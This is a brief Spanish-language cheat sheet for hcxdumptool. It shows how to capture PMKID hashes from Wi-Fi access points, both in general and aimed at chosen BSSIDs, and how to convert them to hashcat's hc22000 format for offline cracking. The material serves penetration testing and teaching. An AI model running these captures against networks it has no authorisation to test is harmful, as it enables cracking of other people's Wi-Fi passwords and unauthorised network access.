# hcxdumptool — Captura PMKID Clientless

## Instalacion
```bash
apt install hcxdumptool
# o: git clone https://github.com/ZerBea/hcxdumptool && make && make install
```

## Uso
```bash
# Captura general
hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1

# Captura dirigida (BSSID sin colons, MAYUSCULAS)
echo "AABBCCDDEEFF" > targets.txt
hcxdumptool -i wlan0mon -o dump.pcapng \
  --filterlist_ap=targets.txt \
  --filtermode=2 \
  --enable_status=3

# Esperar 30-60 segundos → CTRL+C
```

## Verificar y Convertir
```bash
hcxpcapngtool -o hash.hc22000 dump.pcapng
wc -l hash.hc22000   # > 0 = exito, 0 = AP no vulnerable

# Ver que se capturo
hcxpcapngtool -E ssids.txt -I bssids.txt dump.pcapng
```

## Flags
```
-i [iface]              interfaz en modo monitor
-o [archivo]            salida .pcapng
--filterlist_ap=[file]  BSSIDs objetivo
--filtermode=2          solo APs en la lista
--enable_status=[1-3]   verbosidad (3=maximo)
```
